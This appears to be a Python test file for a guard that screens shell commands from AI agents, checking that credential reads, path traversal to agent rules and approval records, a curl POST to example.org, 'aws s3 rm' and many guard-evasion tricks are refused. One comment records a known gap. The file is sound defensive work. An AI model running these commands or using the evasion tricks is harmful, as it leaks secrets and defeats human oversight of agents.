        git(self.p.root, 'add', '.factory/config.json')  # the merge job takes the guard's settings from main
        git(self.p.root, 'commit', '-qm', 'the owner answered: nothing here reaches a cloud')
        git(self.p.root, 'push', '-q', 'origin', 'main')
        answers.record(
            dict(self.cfg, **extra), self.p.root, answers.REACH_ITEM, deploysigns.digest(self.p.root), 'the-owner'
        )
        self.how = {'spec_reviewer': 'empty'}  # a tool with no wired hook (the gpt side), no record of the guard
        self.cycle(12)
        self.assertIn('1.s', self.p.landed())
        said = ' '.join(c['body'] for c in self.job.comments(self.job.prs[0]['number']))
        self.assertIn("by the owner's record", said)

    def test_a_role_that_does_not_review_dismisses_nothing_and_the_empty_name_is_refused(self):
        from sfk import github
        from sfk.common import FactoryError

        self.how = {'builder': 'empty', 'spec_writer': 'empty'}
        self.cycle(12)
        self.assertFalse([x for x in self.job.log if x[0] == 'dismiss'])
        with self.assertRaises(FactoryError):
            github.GitHub.dismiss_reviews(None, 1, 'm', '')
        with self.assertRaises(FactoryError):
            self.job.dismiss_reviews(1, 'm', '')


class WordsBuiltWhenTheLineRuns(unittest.TestCase):
    """A word built when the command runs (a lister's output, a loop variable, a temp folder's name), and what a script
    run from outside the work area, or written in the same line, may hold. Through the real hook entry."""

    @classmethod
    def setUpClass(cls):
        cls.area = Area(files={'.env': 'TOKEN=abc\n'})

    def ask(self, cmd):
        return self.area.ask(cmd)

    def blocked(self, *cmds, says=''):
        for c in cmds:
            no, why = self.ask(c)
            self.assertTrue(no, '%s was allowed' % c)
            self.assertIn(says, why, c)
            self.assertFalse(Path(self.area.env['FACTORY_HALT_FILE']).exists(), 'the team was halted by ' + c)

    def allowed(self, *cmds):
        for c in cmds:
            no, why = self.ask(c)
            self.assertFalse(no, '%s was refused: %s' % (c, why))

    def test_a_listers_output_handed_to_a_reader_is_judged_as_a_broad_read_and_halts_no_one(self):
        self.blocked(
            'cat $(git ls-files)',
            'cat $(ls)',
            'cat `git ls-files`',
            'cat $(find . -type f)',
            'grep -r x $(git ls-files)',
            'git ls-files | xargs cat',
            'for f in $(git ls-files); do cat "$f"; done',
            'for f in $(ls); do head -1 $f; done',
            says='would also read .env',
        )

    def test_a_word_built_some_other_way_is_refused_for_that_one_call_with_the_way_out(self):
        self.blocked(
            'while read f; do cat "$f"; done < list.txt',
            'cat "$X"',
            'cat $tmp/a',
            says='a name built when the command runs',
        )

    def test_a_brace_sequence_of_numbers_or_letters_is_plain_text_and_halts_no_one(self):
        self.allowed('echo {1..3}', 'echo {a..c}', 'echo {1..9..2}x', 'echo f{1..3}.txt', 'echo {1..500}')
        self.assertTrue(self.ask('echo .{e..f}nv')[0])  # it builds a credential file's name: that one is a halt

    def test_a_loop_variable_over_literal_words_is_judged_with_those_words_in_its_place(self):
        self.allowed('for f in a.js; do cat $f; done', 'for f in README.md src/a.ts; do cat "$f"; done')
        self.blocked('for f in .env; do cp $f x; done', says='credential file')
        self.blocked('for f in a.js; do cp $f $f.bak; done', says="outside this task's paths")  # judged as written out
        self.blocked('for f in $X; do cp $f $f.bak; done', says='a name built when the command runs')

    def test_a_lister_with_no_credential_file_beside_it_and_plain_names_still_run(self):
        self.allowed('cat README.md src/a.ts', 'git ls-files', 'ls', 'echo $(ls)')

    def test_a_temp_folder_made_in_the_same_line_is_a_path_in_the_temp_folder(self):
        self.allowed(
            'tmp=$(mktemp -d); cp README.md $tmp/a; cat $tmp/a',
            'tmp=$(mktemp -d) && echo hi > "$tmp/x" && rm -rf "$tmp"',
        )

    def test_a_script_from_outside_the_work_area_that_cannot_be_read_is_refused(self):
        big = self.area.tmp / 'big.sh'
        big.write_text('# x\n' * 200000)  # past what the guard reads
        self.blocked('bash %s' % big, says='cannot be read is not run')
        self.allowed('bash ../../../../tmp/nonexist.sh')  # nothing is there to run

    def test_a_script_from_outside_the_work_area_is_read_and_judged_as_one_inside_is(self):
        out = self.area.tmp / 'outside.sh'
        out.write_text('git push origin HEAD\n')
        self.blocked('bash %s' % out, says='holds a release command')
        out.write_text('echo fine\n')
        self.allowed('bash %s' % out)

    def test_a_script_written_and_run_in_one_line_is_refused(self):
        self.blocked(
            'echo "echo 1" > /tmp/zz.sh; bash /tmp/zz.sh',
            'printf "echo 1" > /tmp/zz.sh && sh /tmp/zz.sh',
            'cp /tmp/a.sh /tmp/b.sh && bash /tmp/b.sh',
            says='write the script in one call and run it in the next',
        )

    def test_the_object_reader_of_git_runs_only_in_its_checking_form(self):
        self.allowed(
            'git cat-file --batch-check',
            'git cat-file -p HEAD:README.md',
            'git cat-file -t HEAD',
            'git cat-file -s HEAD:README.md',
        )
        self.blocked(
            'git cat-file --batch',
            'git cat-file --batch-all-objects',
            'git cat-file --batch-check --batch',
            says='git cat-file',
        )


class TheReviewsThatCount(unittest.TestCase):
    """`guarded_reviews` and the real `GitHub.dismiss_reviews` against stand-ins of the API: an unguarded review is
    neutralised in its place (never dropped, so an older approval of the account does not come back), a request for
    changes stands, and what GitHub refuses is never asked of it."""

    H1, H2 = 'a' * 40, 'b' * 40

    class Stub:
        def __init__(self, comments=(), me='ci-bot'):
            self.cs, self.me = list(comments), me

        def login(self):
            return self.me

        def comments(self, n):
            return self.cs

    CFG = {'accounts': {'builder': 'bld', 'reviewer': 'rev', 'reviewer2': '', 'runner': 'run-bot'}}

    def review(self, i, state='APPROVED', head=None, who='rev'):
        return {'id': i, 'state': state, 'commit_id': head or self.H1, 'body': '', 'user': {'login': who}}

    def line(self, i, head=None, who='run-bot', **more):
        c = {'user': {'login': who}, 'body': 'Factory: guarded review %d by rev on %s' % (i, head or self.H1)}
        return dict(c, **more)

    def counted(self, reviews, comments, head=None, carried=(), me='ci-bot'):
        from sfk import mergejob

        got = mergejob.guarded_reviews(self.Stub(comments, me), self.CFG, 1, reviews)
        return sorted(mergejob.approvers(got, head or self.H1, 'bld', carried))

    def test_an_older_guarded_approval_does_not_come_back_over_a_later_unguarded_review(self):
        old = self.review(10)
        for later in ('APPROVED', 'CHANGES_REQUESTED'):
            now = self.review(20, later)
            self.assertEqual(self.counted([old, now], [self.line(10)]), [], later)

    def test_the_other_order_keeps_the_guarded_approval_and_a_request_for_changes_needs_no_line(self):
        self.assertEqual(
            self.counted([self.review(20, 'CHANGES_REQUESTED'), self.review(10)], [self.line(10)]), ['rev']
        )
        self.assertEqual(self.counted([self.review(10), self.review(20, 'CHANGES_REQUESTED')], [self.line(10)]), [])
        from sfk import flow, mergejob

        got = mergejob.guarded_reviews(
            self.Stub([self.line(10)]), self.CFG, 1, [self.review(10), self.review(20, 'CHANGES_REQUESTED')]
        )
        self.assertEqual({v[0] for v in flow.latest_marked(got, self.H1).values()}, {'changes'})  # no dismissal

    def test_the_same_across_a_carried_head(self):
        old = self.review(10, head=self.H1)
        newer = self.review(20, head=self.H2)  # unguarded, on the head that now stands
        self.assertEqual(self.counted([old, newer], [self.line(10)], head=self.H2, carried=(self.H1,)), [])
        self.assertEqual(
            self.counted([old, newer], [self.line(10), self.line(20, self.H2)], head=self.H2, carried=(self.H1,)),
            ['rev'],
        )

    def test_a_review_or_a_comment_of_a_deleted_account_counts_as_nothing_and_stops_nothing(self):
        gone = {'id': 5, 'state': 'APPROVED', 'commit_id': self.H1, 'body': '', 'user': None}
        stray = {'user': None, 'body': 'Factory: guarded review 10 by rev on %s' % self.H1}
        self.assertEqual(self.counted([gone, self.review(10)], [stray, self.line(10)]), ['rev'])
        self.assertEqual(self.counted([gone], [stray]), [])

    def test_the_line_of_an_edited_comment_is_ignored(self):
        edited = self.line(10, created_at='2026-01-01T00:00:00Z', updated_at='2026-01-02T00:00:00Z')
        same = self.line(10, created_at='2026-01-01T00:00:00Z', updated_at='2026-01-01T00:00:00Z')
        self.assertEqual(self.counted([self.review(10)], [edited]), [])
        self.assertEqual(self.counted([self.review(10)], [same]), ['rev'])

    def test_a_line_counts_from_the_runner_and_from_the_merge_jobs_own_account_and_from_no_one_else(self):
        self.assertEqual(self.counted([self.review(10)], [self.line(10, who='ci-bot')], me='ci-bot'), ['rev'])
        self.assertEqual(self.counted([self.review(10)], [self.line(10, who='ci-bot')], me='someone'), [])
        self.assertEqual(self.counted([self.review(10)], [self.line(10, who='the-owner')]), [])

    def dismissals(self, reviews, who, **kw):
        """The ids the real `dismiss_reviews` asks GitHub to dismiss, against an API that refuses what it refuses."""
        from sfk import github
        from sfk.common import FactoryError

        asked = []
        gh = github.GitHub.__new__(github.GitHub)
        gh.reviews = lambda n: reviews
        gh.r = lambda path: path

        def api(path, method='GET', body=None, **kw):
            i = int(path.split('/')[-2])
            row = next(r for r in reviews if r['id'] == i)
            if row['state'] not in ('APPROVED', 'CHANGES_REQUESTED'):
                raise FactoryError('GitHub refuses: %s' % row['state'])
            asked.append(i)

        gh.api = api
        gh.dismiss_reviews(1, 'm', who, **kw)
        return asked

    def test_the_real_dismissal_asks_only_for_what_github_accepts_and_only_for_the_account(self):
        rows = [
            self.review(1, 'COMMENTED'),
            self.review(2, 'DISMISSED'),
            self.review(3),
            self.review(4, who='other'),
            self.review(5, 'CHANGES_REQUESTED'),
        ]
        both = dict(states=('APPROVED', 'CHANGES_REQUESTED'))
        self.assertEqual(self.dismissals(rows, 'rev', **both), [3, 5])
        self.assertEqual(self.dismissals(rows, 'REV', **both), [3, 5])
        self.assertEqual(self.dismissals(rows, None, **both), [3, 4, 5])
        self.assertEqual(self.dismissals(rows, 'rev'), [3])  # the default is approvals: a block is not taken off
        self.assertEqual(self.dismissals(rows, None), [3, 4])
        self.assertEqual(self.dismissals(rows, 'rev', states=('CHANGES_REQUESTED',)), [5])

    def test_the_real_dismissal_reads_a_deleted_accounts_review_without_stopping(self):
        rows = [dict(self.review(1), user=None), self.review(3)]
        self.assertEqual(self.dismissals(rows, 'rev'), [3])


class PoolOfTwoSaysWhereTheGuardAloneStands(unittest.TestCase):
    """In a pool of two the runner acts as the reviewing account: the owner is told where they choose it and where
    they look later."""

    def test_set_ups_question_and_the_doctors_line_both_say_it(self):
        from freshstart import account
        from protection import keys

        self.assertIn('rests on the guard alone', keys.QUESTION)
        got = [('reviewer', 't', 'ci', '', ''), ('merger', 't', 'ci', '', '')]
        said = account.shared(dict(account.DEFAULTS, **{account.POOL: 'two'}), got)
        self.assertIn('rests on the guard alone', said)
        self.assertNotIn('rests on the guard alone', account.shared({}, [('builder', 't', 'x', '', '')]))


class TheRecordCoversAPullRequest(unittest.TestCase):
    """`hookcanary.not_covered` against a real repository: the owner's record covers a pull request only while it
    stands, and nothing it changes is named like a deploy file, is a workflow or a caller of scripts, or holds a sign of
    a deploy that main's own scan did not already hold; what cannot be listed or read is not covered."""

    def setUp(self):
        self.tmp, self.root = helpers.repo_with_origin()
        (self.root / 'README.md').write_text('a project\n')
        git(self.root, 'add', '-A')
        git(self.root, 'commit', '-qm', 'the project')
        git(self.root, 'push', '-q', 'origin', 'main')
        self.cfg = {'main': 'main'}

    def head(self, files):
        self.n = getattr(self, 'n', 0) + 1
        git(self.root, 'checkout', '-qb', 'task/%d' % self.n)
        for rel, text in files.items():
            (self.root / rel).parent.mkdir(parents=True, exist_ok=True)
            (self.root / rel).write_bytes(text if isinstance(text, bytes) else text.encode())
        git(self.root, 'add', '-A')
        git(self.root, 'commit', '-qm', 'the change')
        sha = subprocess.run(
            ['git', '-C', str(self.root), 'rev-parse', 'HEAD'], capture_output=True, text=True
        ).stdout.strip()
        git(self.root, 'checkout', '-q', 'main')
        return sha

    def why(self, files, listed='all', stands=True):
        head = self.head(files)
        names = list(files) if listed == 'all' else listed

        class Gh:
            def changed_files(self, base, h):
                return names

        from freshstart import signscan

        def judged(cfg, root):
            self.fetching = bool(signscan.FETCH)  # main is fetched before the record is read
            return stands

        with mock.patch.object(agents.hookcanary, 'stands', judged):
            return agents.hookcanary.not_covered(Gh(), self.cfg, self.root, head if listed != 'nohead' else '0' * 40)

    def test_a_plain_change_is_covered_and_main_is_fetched_before_the_record_is_read(self):
        self.assertEqual(self.why({'src/a.ts': 'export const a = 1\n', 'scripts/ship.sh': 'echo hi\n'}), '')
        self.assertTrue(self.fetching)

    def test_a_name_a_workflow_a_caller_and_a_new_sign_each_leave_it_uncovered(self):
        for files, said in (
            ({'ops/deploy.sh': 'echo hi\n'}, 'named like a deploy file'),
            ({'.github/workflows/ci.yml': 'on: push\n'}, 'a workflow'),
            ({'Makefile': 'all:\n\ttrue\n'}, 'names the scripts a build runs'),
            ({'package.json': '{}\n'}, 'names the scripts a build runs'),
            ({'scripts/ship.sh': 'kubectl apply -f x.yaml\n'}, 'now holds a sign of a deploy'),
            ({'scripts/up.sh': 'terraform apply\n'}, 'now holds a sign of a deploy'),
        ):
            self.assertIn(said, self.why(files), files)

    def test_a_file_a_deploy_script_names_is_not_covered_and_the_deploy_names_that_were_missing_are_names(self):
        (self.root / 'scripts').mkdir()
        (self.root / 'scripts' / 'deploy.sh').write_text('. lib/helpers.sh\nkubectl apply -f k.yaml\n')
        (self.root / 'lib').mkdir()
        (self.root / 'lib' / 'helpers.sh').write_text('TARGET=staging\n')
        git(self.root, 'add', '-A')
        git(self.root, 'commit', '-qm', 'a deploy script that sources a helper')
        git(self.root, 'push', '-q', 'origin', 'main')
        self.assertIn('names (a script it runs)', self.why({'lib/helpers.sh': 'TARGET=prod\n'}))
        self.assertEqual(self.why({'src/other.ts': 'export const x = 1\n'}), '')
        for name in ('Pulumi.yaml', 'Pulumi.prod.yaml', 'sam.yaml', 'template.yaml', 'infra/template.yaml'):
            self.assertIn('named like a deploy file', self.why({name: 'a: 1\n'}), name)

    def test_a_folder_a_pattern_a_variable_or_a_module_path_in_a_deploy_script_names_what_is_in_the_folder(self):
        (self.root / 'scripts').mkdir()
        for text, changed in (
            ('kubectl apply -f manifests/\n', 'manifests/web.yaml'),
            ('helm upgrade app charts/app\n', 'charts/app/values.yaml'),
            ('for f in lib/*.sh; do . "$f"; done\nkubectl apply -f k.yaml\n', 'lib/extra.sh'),
            ('h=helpers; . lib/$h.sh\nkubectl apply -f k.yaml\n', 'lib/helpers.sh'),
            ('python3 -m tools.release\nkubectl apply -f k.yaml\n', 'tools/helper.py'),
            ('. LIB/Helpers.sh\nkubectl apply -f k.yaml\n', 'lib/helpers.sh'),
        ):
            (self.root / 'scripts' / 'deploy.sh').write_text('#!/bin/sh\n' + text + 'kubectl apply -f k.yaml\n')
            git(self.root, 'add', '-A')
            git(self.root, 'commit', '-qm', 'a deploy script')
            git(self.root, 'push', '-q', 'origin', 'main')
            with self.subTest(text=text):
                self.assertIn('names (a script it runs)', self.why({changed: 'X=1\n'}))
        self.assertEqual(self.why({'src/unrelated.ts': 'export const x = 1\n'}), '')

    def test_the_scan_is_made_once_for_each_tip_and_head(self):
        head = self.head({'src/a.ts': 'x\n'})

        class Gh:
            calls = 0

            def changed_files(self, base, h):
                Gh.calls += 1
                return ['src/a.ts']

        with mock.patch.object(agents.hookcanary, 'stands', lambda cfg, root: True):
            agents.hookcanary.COVERED.clear()
            for _ in range(3):
                agents.hookcanary.not_covered(Gh(), self.cfg, self.root, head)
        self.assertEqual(Gh.calls, 1)

    def test_what_cannot_be_listed_or_read_is_not_covered_and_a_record_that_no_longer_stands_covers_nothing(self):
        self.assertIn('cannot be listed', self.why({'src/a.ts': 'x\n'}, listed=None))
        self.assertIn('cannot be read here', self.why({'src/a.ts': 'x\n'}, listed='nohead'))
        self.assertIn('cannot be read as text', self.why({'src/blob.bin': b'\0\1\2'}))
        self.assertIn('no longer stands', self.why({'src/a.ts': 'x\n'}, stands=False))


class GluedPunctuationEndsACommand(Case):
    """A `)` glued to `;`, `&&`, `||`, `|` or `&` is one token for the lexer; the command after it is its own."""

    TARGETS = (
        'cat ../../../AGENTS.md',
        'cat ../../../../.factory-records/NAME/approvals/x.json',
        'rm -rf ../../../.factory',
        'sh -c "cat ../../../AGENTS.md"',
    )
    FIRST = ('echo $(date)', 'echo `date`', '(echo a)', 'x=$(date)', 'echo $((1+1))')

    def test_the_command_after_any_separator_is_judged_whether_the_separator_is_glued_or_spaced(self):
        for first in self.FIRST:
            for sep in (';', '&&', '||', '|', '&', ' ; ', ' && ', ' || ', ' | ', ' & ', ';;', '|&', ' |& '):
                for target in self.TARGETS:
                    cmd = first + sep + target
                    with self.subTest(cmd=cmd):
                        no, _ = self.area.ask(cmd)
                        self.assertTrue(no, cmd + ' was allowed')

    def test_other_ways_to_start_a_command_are_judged_too(self):
        t = 'cat ../../../AGENTS.md'
        for cmd in (
            'echo a;(%s)' % t,
            'echo a&&(%s)' % t,
            'echo "$(%s)"' % t,
            'echo $( (%s) )' % t,
            'echo a&>/dev/null;%s' % t,
            'echo a>&2;%s' % t,
            'echo a 2>&1|%s' % t,
            'diff <(%s) /dev/null' % t,
            'echo a&&{ %s;}' % t,
            'f(){ %s;};f' % t,
            'echo a <<< "b";%s' % t,
            'for i in 1; do %s; done' % t,
            'if true; then %s; fi' % t,
        ):
            with self.subTest(cmd=cmd):
                self.assertTrue(self.area.ask(cmd)[0], cmd + ' was allowed')

    def test_plain_commands_with_the_same_punctuation_still_run(self):
        self.allowed('echo $(date);cat README.md', '(echo a);cat README.md', 'x=$(date)&&cat README.md')


class ShellOptionsAreNotCode(unittest.TestCase):
    """`-e` is code for perl and ruby and errexit for a shell, whose code option is `-c`: a script a shell is given
    after options is judged as one it is given alone, inside the work area and outside it."""

    @classmethod
    def setUpClass(cls):
        cls.area = Area(files={'s.sh': 'git push origin HEAD:main\n', 'ok.sh': 'echo fine\n'})

    def test_a_script_with_a_release_word_is_refused_after_any_shell_options(self):
        outside = self.area.tmp / 'outside.sh'
        outside.write_text('git push origin HEAD:main\n')
        for shell in ('bash', 'sh', 'zsh', 'dash', 'ksh', 'mksh', 'ash'):
            for opts in ('', '-e ', '-x -e ', '-ex ', '-eu ', '-o errexit ', '-e -- '):
                for script in ('s.sh', str(outside)):
                    cmd = '%s %s%s' % (shell, opts, script)
                    with self.subTest(cmd=cmd):
                        no, why = self.area.ask(cmd)
                        self.assertTrue(no, cmd + ' was allowed')
                        self.assertIn('release', why)

    def test_code_given_with_the_shells_own_option_and_a_plain_script_still_run(self):
        for cmd in ('bash -e ok.sh', 'bash -c "echo hi"', 'bash -ec "echo hi"', 'sh -x ok.sh', 'perl -e "print 1"'):
            with self.subTest(cmd=cmd):
                no, why = self.area.ask(cmd)
                self.assertFalse(no, '%s was refused: %s' % (cmd, why))


class WhatTheLineAlreadySays(unittest.TestCase):
    """A name given a plain value once in the line stands for it; `$PWD`, `$(pwd)` and the top of the work area are the
    work area, `$HOME/` is the run's own home; a loop over words or a pattern is judged with them in its place; a
    temp folder made in the line stays inside the temp folder. Through the real hook entry."""

    @classmethod
    def setUpClass(cls):
        cls.area = Area(files={'.env': 'TOKEN=abc\n', 'a.js': 'x\n', 'b.js': 'y\n'})

    def ask(self, cmd):
        return self.area.ask(cmd)

    def test_ordinary_lines_run(self):
        for cmd in (
            'echo {1..3}',
            'for i in {1..3}; do echo $i; done',
            'cat "$PWD/README.md"',
            'ls "$(pwd)/src"',
            'ls "$HOME/.cache"',
            'cat "$(git rev-parse --show-toplevel)/README.md"',
            'x=src; ls "$x"',
            'F=src/a.ts; wc -l "$F"',
            'for f in a.js b.js; do wc -l $f; done',
            'for f in *.js; do wc -l $f; done',
            'git ls-files "*.py" | xargs python3 -m pyflakes',
            'git diff --name-only | xargs python3 -m pyflakes',
            'python3 -c "print($((1+1)))"',
            'n=$(wc -l < README.md); echo $n',
            'tmp=$(mktemp -d); echo hi > "$tmp/x"; rm -rf "$tmp"',
            'tmp=$(mktemp -d); trap \'rm -rf "$tmp"\' EXIT; echo hi',
            'docker run -v $(pwd):/w alpine ls',
            'docker run -v $PWD:/w alpine ls',
        ):
            with self.subTest(cmd=cmd):
                no, why = self.ask(cmd)
                self.assertFalse(no, '%s was refused: %s' % (cmd, why))

    def test_a_loop_over_a_pattern_is_the_broad_read_and_the_work_area_names_reach_the_credential_file(self):
        for cmd in ('for f in *; do cat $f; done', 'grep -r token $(pwd)'):
            with self.subTest(cmd=cmd):
                no, why = self.ask(cmd)
                self.assertTrue(no, cmd)
                self.assertFalse(Path(self.area.env['FACTORY_HALT_FILE']).exists())

    def test_a_name_given_a_value_more_than_once_or_not_at_the_top_or_after_its_use_is_a_built_word(self):
        for cmd in (
            'tmp=$(mktemp -d); (tmp=../../..; cat "$tmp/AGENTS.md")',
            'tmp=$(mktemp -d); if true; then tmp=../../..; fi; cat "$tmp/AGENTS.md"',
            'tmp=$(mktemp -d) && tmp=../../.. && cat "$tmp/AGENTS.md"',
            'tmp=$(mktemp -d); tmp=$(echo ../../..); cat "$tmp/AGENTS.md"',
            'cat $tmp/a; tmp=$(mktemp -d)',
            'echo a; cat "$x/README.md"; x=src',
            'x=a; x=../../..; cat "$x/AGENTS.md"',
            'x=../../..; cat "$x/AGENTS.md"',
        ):
            with self.subTest(cmd=cmd):
                self.assertTrue(self.ask(cmd)[0], cmd + ' was allowed')

    def test_mktemp_is_not_told_to_make_its_folder_in_the_owners_checkout_even_when_that_is_under_the_temp_folder(self):
        root = str(self.area.root)
        for cmd in (
            'TMPDIR=%s mktemp -d' % root,
            'TMPDIR=%s/.git/hooks mktemp -d' % root,
            'x=$(TMPDIR=%s mktemp -d); echo $x' % root,
        ):
            with self.subTest(cmd=cmd):
                self.assertTrue(self.ask(cmd)[0], cmd + ' was allowed')
                Path(self.area.env['FACTORY_HALT_FILE']).unlink(missing_ok=True)
        self.assertFalse(self.ask('TMPDIR=%s mktemp -d' % tempfile.gettempdir())[0])

    def test_a_path_built_from_the_temp_folder_stays_in_it_and_mktemp_stays_in_it_too(self):
        for cmd in (
            'tmp=$(mktemp -d); rm -rf "$tmp/.."',
            'tmp=$(mktemp -d); cd "$tmp/../.."',
            'TMPDIR=../../.. mktemp -d',
            'tmp=$(TMPDIR=../../.. mktemp -d); cat "$tmp/AGENTS.md"',
            'export TMPDIR=/root; mktemp -d',
        ):
            with self.subTest(cmd=cmd):
                self.assertTrue(self.ask(cmd)[0], cmd + ' was allowed')
        inside = os.path.join(tempfile.gettempdir(), 'x')
        self.assertFalse(self.ask('TMPDIR=%s mktemp -d' % inside)[0])


class OutsideScriptsAreJudgedLineByLine(unittest.TestCase):
    """A shell script from outside the work area is judged line by line by the guard that judges a typed line, reads
    included; a line that sources or runs another script is followed (three deep), else the script is refused. A
    program file of an interpreter (python, node) is judged by the word lists only."""

    @classmethod
    def setUpClass(cls):
        cls.area = Area(files={'.env': 'T=1\n'})
        cls.dir = cls.area.tmp / 'out'
        cls.dir.mkdir()

    def script(self, name, body):
        path = self.dir / name
        path.write_text('#!/bin/sh\n# a comment\n' + body)
        return str(path)

    def test_a_line_that_reads_or_asks_for_what_a_typed_line_may_not_refuses_the_script(self):
        for body in (
            'cat ../../../AGENTS.md\n',
            'cat .env\n',
            'gh auth token\n',
            'echo fine\ncat ../../../../.factory-records/NAME/approvals/x.json\n',
            'x=$(date); cat ../../../AGENTS.md\n',
        ):
            path = self.script('a.sh', body)
            with self.subTest(body=body):
                for cmd in ('bash ' + path, 'sh -e ' + path, '. ' + path, 'source ' + path):
                    no, why = self.area.ask(cmd)
                    self.assertTrue(no, cmd + ' was allowed')
                    self.assertIn('a line of it is refused', why)

    def test_a_plain_script_runs_and_one_that_runs_another_is_followed(self):
        good = self.script('good.sh', 'echo fine\nls\n')
        bad = self.script('bad.sh', 'cat .env\n')
        self.assertFalse(self.area.ask('bash ' + good)[0])
        self.assertFalse(self.area.ask('bash ' + self.script('outer.sh', 'bash %s\n' % good))[0])
        for how in ('bash %s', '. %s', 'source %s'):
            outer = self.script('outer.sh', how % bad + '\n')
            self.assertTrue(self.area.ask('bash ' + outer)[0], how)

    def test_a_line_the_classifier_refuses_typed_alone_refuses_the_script_too(self):
        typed = 'curl -X POST -d @x http://example.org/x'
        self.assertTrue(self.area.ask(typed)[0])
        no, why = self.area.ask('bash ' + self.script('post.sh', typed + '\n'))
        self.assertTrue(no)
        self.assertIn('a line of it is refused', why)

    def test_a_word_split_by_a_backslash_and_a_newline_is_joined_first(self):
        no, why = self.area.ask('bash ' + self.script('split.sh', 'aw\\\ns s3 rm s3://b\n'))
        self.assertTrue(no)
        self.assertIn('aws s3 rm', why)
        no, why = self.area.ask('bash ' + self.script('split2.sh', 'cu\\\nrl -X POST -d @x http://example.org/x\n'))
        self.assertTrue(no, 'a split `curl` was run')

    def test_the_chain_is_followed_three_deep_and_no_further(self):
        bad = self.script('s0.sh', 'cat .env\n')
        chain = [bad]
        for i in range(1, 6):
            chain.append(self.script('s%d.sh' % i, 'bash %s\n' % chain[-1]))
        for i, path in enumerate(chain):
            no, why = self.area.ask('bash ' + path)
            self.assertTrue(no, 'depth %d was allowed' % i)
        good = [self.script('g0.sh', 'echo fine\n')]
        for i in range(1, 6):
            good.append(self.script('g%d.sh' % i, 'bash %s\n' % good[-1]))
        self.assertFalse(self.area.ask('bash ' + good[2])[0])  # a short chain of good scripts runs
        no, why = self.area.ask('bash ' + good[5])
        self.assertTrue(no)
        self.assertIn('deeper than the guard follows', why)

    def test_an_interpreters_program_file_is_judged_by_the_word_lists_only(self):
        path = self.dir / 'p.py'
        path.write_text("print(open('.en' + 'v').read())\n")
        self.assertFalse(self.area.ask('python3 ' + str(path))[0])  # the limit: its lines are not read as lines
        path.write_text('import subprocess\nsubprocess.run(["git", "push", "origin", "HEAD"])\n')
        self.assertTrue(self.area.ask('python3 ' + str(path))[0])


class ReadersFedByAListNobodySees(unittest.TestCase):
    """A reader whose file names come from somewhere the line does not spell out (xargs fed by a redirect or `-a FILE`,
    mapfile into an array, `$(< file)`) is a broad read when a lister feeds it, and is refused for the call otherwise;
    never allowed unjudged. A tracked credential file is in the project. Through the real hook entry."""

    @classmethod
    def setUpClass(cls):
        cls.area = Area(files={'.env': 'TOKEN=abc\n', 'list.txt': '.env\n', 'src/b.ts': 'x\n'})

    def refused(self, cmd):
        no, why = self.area.ask(cmd)
        self.assertFalse(Path(self.area.env['FACTORY_HALT_FILE']).exists(), 'the team was halted by ' + cmd)
        return no, why

    def test_names_fed_to_a_reader_from_a_file_are_refused_for_the_call(self):
        for cmd in (
            'xargs cat < list.txt',
            'xargs -a list.txt cat',
            'xargs --arg-file=list.txt cat',
            'xargs --arg-file list.txt head',
            'xargs -I{} cat {} < list.txt',
            'xargs -n1 cat < list.txt',
            'xargs sed -n 1p < list.txt',
            'xargs grep x < list.txt',
            'xargs wc -l < list.txt',
            'xargs awk 1 < list.txt',
            'xargs cat < <(cat list.txt)',
            'mapfile -t a < <(ls -a); cat "${a[@]}"',
            'readarray -t a < list.txt; cat "${a[@]}"',
            'read -a a < list.txt; cat "${a[@]}"',
            'cat $(< list.txt)',
            'cat $(cat list.txt)',
        ):
            with self.subTest(cmd=cmd):
                no, why = self.refused(cmd)
                self.assertTrue(no, cmd + ' was allowed')

    def test_names_fed_by_a_lister_are_the_broad_read_of_the_tree(self):
        for cmd in ('xargs cat < <(ls -a)', 'xargs -a <(ls -a) cat', 'xargs -0 cat < <(find . -print0)'):
            with self.subTest(cmd=cmd):
                no, why = self.refused(cmd)
                self.assertTrue(no, cmd)
                self.assertIn('would also read .env', why)

    def test_a_feed_that_names_nothing_and_a_program_that_reads_no_content_still_run(self):
        for cmd in (
            'xargs cat < /dev/null',
            'git ls-files "*.ts" | xargs wc -l',
            'xargs echo < list.txt',
        ):
            with self.subTest(cmd=cmd):
                no, why = self.refused(cmd)
                self.assertFalse(no, '%s was refused: %s' % (cmd, why))


class ReadersFedByAListInATreeWithNoCredentialFile(unittest.TestCase):
    """The file-fed rule does not wait for a credential file to be there: names no one can see are not judged."""

    @classmethod
    def setUpClass(cls):
        cls.area = Area(files={'list.txt': 'src/b.ts\n', 'src/b.ts': 'x\n'})

    def test_a_reader_fed_from_a_file_is_refused_even_when_the_tree_holds_no_credential_file(self):
        for cmd in ('xargs cat < list.txt', 'xargs -a list.txt wc -l'):
            no, why = self.area.ask(cmd)
            self.assertTrue(no, cmd)
            self.assertIn('read from a file or a list the line does not spell out', why)

    def test_a_process_substitution_given_to_xargs_is_no_file_it_runs(self):
        no, why = self.area.ask('xargs -a <(ls) echo hi')
        self.assertFalse(no, why)


class ProgramFilesAreTheirScripts(unittest.TestCase):
    """A package script an agent does not run by name is not run by the path of the file it runs either (`node --import
    tsx file`, `tsx file`, `npx tsx file`, `python -m mod`); a file left out of the work area is not run by an
    interpreter, as it is not read. Through the real hook entry."""

    @classmethod
    def setUpClass(cls):
        cls.area = Area(files={'docs/archive/old.py': 'print(1)\n', 'tools/x.py': 'print(2)\n'})

    def test_the_file_of_a_script_that_is_refused_by_name_is_refused_by_path(self):
        self.assertTrue(self.area.ask('npm run provision')[0])
        for cmd in (
            'node --import tsx apps/api/src/cli/provision.ts',
            'node apps/api/src/cli/provision.ts',
            'tsx apps/api/src/cli/provision.ts',
            'npx tsx apps/api/src/cli/migrate.ts',
            'cd apps/api && node --import tsx src/cli/migrate.ts',
        ):
            with self.subTest(cmd=cmd):
                no, why = self.area.ask(cmd)
                self.assertTrue(no, cmd + ' was allowed')
                self.assertIn('is the file the package script', why)

    def test_a_file_left_out_of_the_work_area_is_not_run_by_an_interpreter(self):
        for cmd in ('python3 docs/archive/old.py', 'python3 -m docs.archive.old'):
            with self.subTest(cmd=cmd):
                no, why = self.area.ask(cmd)
                self.assertTrue(no, cmd)
                self.assertIn('hidden from agents', why)

    def test_the_checks_and_an_ordinary_program_file_still_run(self):
        for cmd in ('npm test', 'npm run typecheck', 'python3 tools/x.py'):
            with self.subTest(cmd=cmd):
                no, why = self.area.ask(cmd)
                self.assertFalse(no, '%s was refused: %s' % (cmd, why))


class PackageScriptsThatAreTheProjectsChecks(unittest.TestCase):
